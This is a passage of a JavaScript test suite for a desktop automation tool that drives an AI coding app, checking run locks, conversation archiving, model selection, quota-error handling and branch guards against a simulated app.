  writeFileSync(lockFile(context), JSON.stringify({ pid: 999999999, expiresAt: Date.now() + 60 * 60_000, app: true, conversation: 'Gone Task - ws - Antigravity', marker: NONCE, project: 'ws' }));
  const { envelope } = await run(context);
  assert.ok(names(context).indexOf('load-older') < 0 || names(context).indexOf('load-older') > names(context).indexOf('send'), 'no press before the lock');
  assert.notEqual(envelope.evidence.blocked_reason, 'locked', envelope.warnings.join(' | '));
});

// Archiving finished conversations (finolabs/agybird#62).
test('with archiving on, a finished run archives its own conversation from the sidebar', async () => {
  const context = setup({ runningPolls: 1, reply: 'READY' });
  context.env.AGYBIRD_DESKTOP_ARCHIVE = '1';
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.evidence.archived, true);
  assert.equal(envelope.evidence.project, 'ws');
  assert.deepEqual(context.fake().archived, ['Fake Task|ws']);
  const order = names(context);
  assert.ok(order.indexOf('archive-row') > order.indexOf('copy-reply'), 'after the reply was read');
  assert.ok(!order.slice(order.indexOf('copy-reply')).includes('front'), 'the app stays behind');
});

test('archiving is off unless asked, and a failed archive only warns', async () => {
  const off = setup({ runningPolls: 1 });
  assert.equal((await run(off)).envelope.evidence.archived, undefined);
  assert.ok(!names(off).includes('archive-row'));
  const failing = setup({ runningPolls: 1, archiveFails: true });
  failing.env.AGYBIRD_DESKTOP_ARCHIVE = '1';
  const { envelope } = await run(failing);
  assert.equal(envelope.status, 'success');
  assert.ok(envelope.warnings.some((warning) => /was not archived in the app/.test(warning)), JSON.stringify(envelope.warnings));
});

test('a run that ends waiting for an answer is not archived', async () => {
  const context = setup({ dialog: DIALOG, runningPolls: 1 });
  context.env.AGYBIRD_DESKTOP_ARCHIVE = '1';
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'needs_permission');
  assert.ok(!names(context).includes('archive-row'));
});

test('--archive-finished archives listed conversations that are alone and Idle, and skips the rest', async () => {
  const context = setup({ sidebarRows: { 'Done|ws': ['Idle'], 'Going|ws': ['In Progress'], 'Twice|ws': ['Idle', 'Idle'] } });
  const items = ['Done', 'Going', 'Twice', 'Gone'].map((name) => ({ title: `${name} - ws - Antigravity`, project: 'ws' }));
  items.push({ title: 'Odd title', project: 'ws' });
  // A run of 0.4.8 recorded no project: the workspace's own project is taken.
  items[0].project = null;
  // A live run has this conversation: it is never archived.
  items.push({ title: 'Busy - ws - Antigravity', project: 'ws' });
  const runs = join(context.stateDir, 'desktop-runs');
  mkdirSync(runs, { recursive: true });
  writeFileSync(join(runs, 'live.json'), JSON.stringify({ pid: process.pid, marker: 'live', title: 'Busy - ws - Antigravity', project: 'ws', app: true }));
  const { envelope } = await run(context, ['--archive-finished'], JSON.stringify(items));
  assert.equal(envelope.status, 'success');
  assert.deepEqual(envelope.archived, [{ title: 'Done - ws - Antigravity', project: 'ws' }]);
  assert.deepEqual(envelope.skipped.map((entry) => entry.reason.split(':')[0]).sort(), ['active_run', 'no conversation title of its project', 'not_found', 'not_idle', 'several_rows']);
  assert.deepEqual(context.fake().archived, ['Done|ws']);
  for (const name of ['front', 'open-row', 'snapshot']) assert.ok(!names(context).includes(name), `no ${name}`);
  assert.equal(existsSync(lockFile(context)), false);
});

test('a read that redraws without the run\'s message decides nothing; three in a row end the run unread', async () => {
  const once = setup({ runningPolls: 3, reply: 'READY', unmarkedReads: 2 });
  const passed = await run(once);
  assert.equal(passed.envelope.status, 'success', passed.envelope.warnings.join(' | '));
  const gone = setup({ runningPolls: 6, reply: 'READY', unmarkedReads: 9 });
  const failed = await run(gone);
  assert.equal(failed.envelope.status, 'error');
  assert.ok(!names(gone).includes('copy-reply'));
});

// Models and thinking effort on the desktop transport.
test('--model picks a model from the app menu before the paste and reports every model with its effort', async () => {
  const context = setup({ runningPolls: 1, reply: 'READY' });
  const { envelope } = await run(context, ['--model', 'claude-opus-5-5-medium']);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.evidence.model, 'Claude Opus 5.5 Medium');
  assert.equal(envelope.evidence.effort, 'Medium');
  assert.equal(envelope.evidence.models.length, 4);
  const order = names(context);
  assert.ok(order.indexOf('choose-model') < order.indexOf('clipboard-set'));
});

test('an effort the app has not set, or a model it does not list, blocks with nothing pasted', async () => {
  const effort = setup({ runningPolls: 1 });
  const first = (await run(effort, ['--model', 'Claude Opus 5.5', '--effort', 'high'])).envelope;
  assert.equal(first.evidence.blocked_reason, 'effort_mismatch');
  assert.match(first.warnings.join(' '), /set to Medium/);
  assert.ok(!names(effort).includes('clipboard-set'));
  const unknown = setup({ runningPolls: 1 });
  assert.equal((await run(unknown, ['--model', 'gemini-9-ultra'])).envelope.evidence.blocked_reason, 'model_not_listed');
});

test('--model presses the model menu only while the untitled new conversation is on screen', async () => {
  const context = setup({ runningPolls: 1, reply: 'READY', titleBeforeSend: 'Other Chat - ws - Antigravity' });
  const { envelope } = await run(context, ['--model', 'claude-opus-5-5-medium']);
  assert.equal(envelope.status, 'error');
  assert.match(envelope.warnings.join(' '), /other_conversation/);
  assert.notEqual(context.fake().model, 'Claude Opus 5.5 Medium', 'the other conversation keeps its model');
  assert.ok(!names(context).includes('clipboard-set'));
});

const QUOTA_REPLY = 'Error: Individual quota reached. Please upgrade your subscription to increase your limits. Resets in 2h9m12s. (Error ID: x)';

test('a reply that is the app quota error alone, in a turn never seen running, ends model_quota_after_send', async () => {
  const context = setup({ runningPolls: 0, reply: QUOTA_REPLY });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'blocked');
  assert.equal(envelope.evidence.blocked_reason, 'model_quota_after_send');
  assert.equal(envelope.evidence.quota_reset, '2h9m12s');
  assert.equal(envelope.evidence.model, 'Gemini 3.8 Flash Medium');
  assert.deepEqual(envelope.evidence.changed_files, []);
});

test('a real reply that quotes a quota error stays a reply', async () => {
  const ran = setup({ runningPolls: 1, reply: QUOTA_REPLY });
  assert.equal((await run(ran)).envelope.status, 'success');
  const long = setup({ runningPolls: 0, reply: `${QUOTA_REPLY}\nThat error comes from the client's retry loop; see below.` });
  assert.equal((await run(long)).envelope.status, 'success');
});

test('a quota error after Send reports what the turn changed, and read mode still catches a change', async () => {
  const write = setup();
  writeFileSync(write.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ runningPolls: 1, agentError: 'Individual quota reached. Resets in 1h.', onSend: { path: join(write.cwd, 'half.txt'), content: 'x' } }));
  const first = (await run(write, ['--mode', 'write'])).envelope;
  assert.equal(first.evidence.blocked_reason, 'model_quota_after_send');
  assert.deepEqual(first.evidence.changed_files, ['half.txt']);
  const read = setup();
  writeFileSync(read.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ runningPolls: 1, agentError: 'Individual quota reached. Resets in 1h.', onSend: { path: join(read.cwd, 'half.txt'), content: 'x' } }));
  const second = (await run(read)).envelope;
  assert.equal(second.status, 'error');
  assert.deepEqual(second.evidence.changed_files, ['half.txt']);
  assert.match(second.warnings.join(' '), /read mode/);
});

test('an error the app shows in place of the reply ends the turn: a quota error is model_quota_after_send, another is an error', async () => {
  const quota = setup({ runningPolls: 1, agentError: 'Third-party quota reached. Please switch to Gemini models or upgrade your subscription to increase your limits. Resets in 4h41m45s.' });
  const first = (await run(quota)).envelope;
  assert.equal(first.evidence.blocked_reason, 'model_quota_after_send');
  assert.equal(first.evidence.quota_reset, '4h41m45s');
  assert.ok(!names(quota).includes('stop'), 'nothing runs, nothing to stop');
  const other = setup({ runningPolls: 1, agentError: 'Something went wrong.' });
  const second = (await run(other)).envelope;
  assert.equal(second.status, 'error');
  assert.match(second.warnings.join(' '), /answered the turn with an error: Something went wrong/);
});

test('a finished reply with no text on screen (an image) but its own response actions ends the turn: Copy is pressed and the run succeeds', async () => {
  const context = setup({ runningPolls: 1, imageReply: true, reply: '![diagram](diagram.png)' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.ok(names(context).includes('copy-reply'), 'Copy was pressed');
  assert.equal(envelope.response, '![diagram](diagram.png)');
  assertCleanedUp(context);
});

// Guards from the controls research (2026-11-28).
test('the app quota banner blocks model_quota before anything is pasted', async () => {
  const context = setup({ runningPolls: 1, quotaBanner: { text: 'Baseline model quota reached', refresh: '11/29/2026, 1:56:58 AM' } });
  const { envelope } = await run(context);
  assert.equal(envelope.evidence.blocked_reason, 'model_quota');
  assert.equal(envelope.evidence.quota_reset, '11/29/2026, 1:56:58 AM');
  assert.ok(!names(context).includes('clipboard-set'));
});

test('a conversation on another branch than the folder has checked out is refused before the paste', async () => {
  const context = setup({ runningPolls: 1, branch: 'some-other-branch' });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'error');
  assert.match(envelope.warnings.join(' '), /would work on branch "some-other-branch"/);
  assert.ok(!names(context).includes('clipboard-set'));
  const same = setup({ runningPolls: 1, reply: 'READY' });
  const head = spawnSync('git', ['symbolic-ref', '--short', 'HEAD'], { cwd: same.cwd, encoding: 'utf8' }).stdout.trim();
  same.fake();
  writeFileSync(same.env.AGYBIRD_FAKE_DESKTOP_STATE, JSON.stringify({ ...same.fake(), branch: head }));
  const ok = await run(same);
  assert.equal(ok.envelope.status, 'success', ok.envelope.warnings.join(' | '));
  assert.equal(ok.envelope.evidence.branch, head);
});

test('a conversation titled "Upgrade the lockfile" in a project named credits-api is opened and read, not refused as billing', async () => {
  const context = settled({ version: '2.36.0', runningPolls: 4, reply: 'READY', pickerCurrent: 'studio', pickerProjects: ['credits-api'], title: 'Upgrade the lockfile - credits-api - Antigravity' }, { project: 'credits-api' });
  const { envelope } = await run(context, [], 'Upgrade the lockfile.');
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'READY');
  assert.ok(context.fake().pressed.includes('credits-api Project Settings'));
  assert.ok(names(context).includes('open-row'));
});

test('a row behind See all is shown before it counts as missing', async () => {
  const context = settled({ runningPolls: 4, reply: 'READY', sidebarMore: 165 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.ok(names(context).includes('see-all'));
  assert.ok(context.fake().seeAllLocked.every(Boolean), 'See all only while the run holds the app');
});

test('a sidebar that turns title-only after See all is no miss: the on-screen reply decides', async () => {
  const context = settled({ runningPolls: 6, reply: 'READY', sidebarMore: 165, ungroupedAfterSeeAll: true });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  assert.equal(envelope.response, 'READY');
  assert.ok(names(context).includes('see-all'));
  assert.doesNotMatch(envelope.warnings.join(' | '), /did not list the run's conversation/);
});

test('a row that hides behind See all while the app is free is looked for only once the run holds the app again', async () => {
  const context = settled({ runningPolls: 6, reply: 'READY', sidebarMore: 165, sidebarMoreAfter: 2 });
  const { envelope } = await run(context);
  assert.equal(envelope.status, 'success', envelope.warnings.join(' | '));
  const locked = context.fake().seeAllLocked ?? [];
  assert.ok(locked.length > 0, 'See all was pressed');
  assert.ok(locked.every(Boolean), 'never with the app free');
});

